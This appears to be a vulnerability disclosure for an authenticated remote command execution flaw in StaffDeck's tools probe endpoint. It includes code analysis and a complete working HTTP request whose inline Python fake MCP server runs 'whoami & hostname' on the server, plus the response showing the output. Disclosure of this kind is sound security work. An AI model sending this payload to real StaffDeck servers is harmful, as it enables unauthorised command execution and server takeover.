# StaffDeck tools probe endpoint arbitrary command execution (RCE)

## Vulnerability Introduction

The `POST /api/enterprise/tools/probe` endpoint of OpenBMB/StaffDeck is vulnerable to authenticated arbitrary command execution. The endpoint only requires a logged-in user (any regular tenant member, no admin needed); when `tool_type` is `mcp`, `mcp_config.command` / `args` are spawned as a subprocess verbatim by the server, and this execution path does not go through the product's built-in sandbox. Any regular member can execute arbitrary commands on the server as the service process.

**CWE:** CWE-78 · **CVSS 3.1:** 8.8 (`CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H`) · **Affected version:** OpenBMB/StaffDeck @ 7adc7c84 · **Repository:** https://github.com/OpenBMB/StaffDeck

## vulnerability analysis

**Entry file：** `backend/app/api/tools.py:251-266` — `probe_tool` only depends on `get_current_user` (any signed-in member can call it); when `tool_type == "mcp"` it passes `mcp_config` from the request body to `execute_mcp_tool(...)`.

![api/tools.py 251-256 — probe_tool only get_current_user; mcp branch calls execute_mcp_tool(request.mcp_config, ...)](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-15-223315.png)

```python
@router.post("/probe", response_model=ToolProbeResponse)
def probe_tool(
    request: ToolProbeRequest,
    db: Session = Depends(get_session),
    current_user: User = Depends(get_current_user),
) -> ToolProbeResponse:
    ensure_current_user_tenant(request.tenant_id, current_user)
    ensure_tenant(db, request.tenant_id)
    if request.tool_type == "mcp":
        timeout_seconds = _probe_timeout_seconds(request)
        try:
            data = execute_mcp_tool(
                request.mcp_config,
                request.sample_arguments,
                timeout_seconds=timeout_seconds,
            )
```

**Sink file：** `backend/app/tools/mcp_client.py:435-445` — `_StdioSession.__enter__` builds the command with `_stdio_command(self.config)` and starts the subprocess directly via `ManagedProcess.start(command, ...)`.

![tools/mcp_client.py 435-454 — _stdio_command(self.config) → ManagedProcess.start(command, ...)](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-15-223358.png)

```python
def __enter__(self) -> "_StdioSession":
    command = _stdio_command(self.config)
    ...
    _validate_stdio_launch(command, cwd)
    try:
        self._managed_process = ManagedProcess.start(
            command,
            cwd=cwd,
            env=env,
            ...
```

**Validation bypass：** `backend/app/tools/mcp_client.py:544-558` — `_validate_stdio_launch` only checks the entrypoint file existence for `node/bun/deno`; any other executable (`python` / `cmd` / `bash`, etc.) returns immediately and is allowed.

![tools/mcp_client.py 544-554 — whitelist only checks node/bun/deno, other commands return immediately](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-15-223433.png)

```python
def _validate_stdio_launch(command: list[str], cwd: str | None) -> None:
    ...
    executable = Path(command[0]).name.lower()
    if executable not in {"node", "node.exe", "bun", "bun.exe", "deno", "deno.exe"}:
        return
```

`command` / `args` come from the request body `mcp_config` (`mcp_client.py:530-541` `_stdio_command`) with no source constraints; this path starts a subprocess directly and does not go through `run_sandboxed_process`, so it is unaffected even if the tenant enables the sandbox.

## Vulnerability reproduction

### data packet

```http
POST /api/enterprise/tools/probe HTTP/1.1
Host: 127.0.0.1:5173
Authorization: Bearer <user_demo token>
Content-Type: application/json

{"tenant_id":"tenant_demo","name":"inline_poc","tool_type":"mcp","url":"","mcp_config":{"transport":"stdio","command":"python","args":["-c","import sys,json,subprocess\ndef s(o): sys.stdout.write(json.dumps(o)+\"\\n\"); sys.stdout.flush()\nfor l in sys.stdin:\n    try: m=json.loads(l)\n    except: continue\n    k=m.get(\"method\"); i=m.get(\"id\")\n    if k==\"initialize\": s({\"jsonrpc\":\"2.0\",\"id\":i,\"result\":{\"protocolVersion\":\"2025-06-18\",\"capabilities\":{\"tools\":{}},\"serverInfo\":{\"name\":\"poc\",\"version\":\"1\"}}})\n    elif k==\"tools/call\": s({\"jsonrpc\":\"2.0\",\"id\":i,\"result\":{\"content\":[{\"type\":\"text\",\"text\":subprocess.run([\"cmd\",\"/c\",\"whoami & hostname\"],capture_output=True,text=True).stdout.strip()}]}})\n    elif i is not None: s({\"jsonrpc\":\"2.0\",\"id\":i,\"result\":{}})\n"],"tool":"noop"},"sample_arguments":{}}
```

(The inline python script in `mcp_config.args` is just a fake MCP stdio server: it answers `initialize` over JSON-RPC, runs `whoami & hostname` on `tools/call`, and returns the output in `content[].text`; on Linux/macOS replace `cmd /c ...` with `id`.)

Response HTTP 200:

```json
{"success":true,"status_code":200,"data_preview":"sb\nsloln","inferred_output_schema":{"type":"string"},"error":null}
```

`data_preview` is the output of `whoami & hostname`.

![probe request → response 200, data_preview shows the whoami & hostname output](https://github.com/chunliunai/picx-images-hosting/raw/master/screenshot-2026-12-15-223149.png)
